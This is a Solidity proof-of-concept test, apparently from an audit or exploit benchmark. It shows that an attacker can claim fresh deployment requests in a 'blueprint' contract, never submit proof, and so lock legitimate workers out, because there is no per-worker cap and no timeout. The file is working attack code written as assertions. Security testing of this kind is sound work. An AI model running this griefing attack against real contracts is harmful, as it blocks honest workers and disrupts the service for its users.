// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L00_r1 is ExhibitHarness {
    address internal constant LEGIT_WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);

    function _createReq(bytes32 pid) private returns (bytes32 req) {
        req = blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "eyJ0eXBlIjoiREEifQ==",
            "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Baseline: a legitimate worker can claim a fresh deployment request.
        bytes32 pid1 = keccak256("project-1");
        bytes32 req1 = _createReq(pid1);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "legitWorkerClaimsFreshRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "baseline legitimate claim failed");

        // Attack: malicious worker claims fresh requests and never submits proof.
        bytes32 pid2 = keccak256("project-2");
        bytes32 req2 = _createReq(pid2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address boundWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(boundWorker, ATTACKER, "attacker not bound as worker");

        // Demonstrate no per-worker cap: attacker claims another fresh request too.
        bytes32 pid3 = keccak256("project-3");
        bytes32 req3 = _createReq(pid3);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid3, req3);

        (, address boundWorker3) = blueprint.requestDeploymentStatus(req3);
        assertEq(boundWorker3, ATTACKER, "attacker not bound to second request");

        // After attack: legitimate worker cannot claim the fresh request already
        // bound to the malicious worker, and no timeout/reassignment path exists.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "legitWorkerClaimsFreshRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legitimate worker still able to claim attacked request");
    }
}
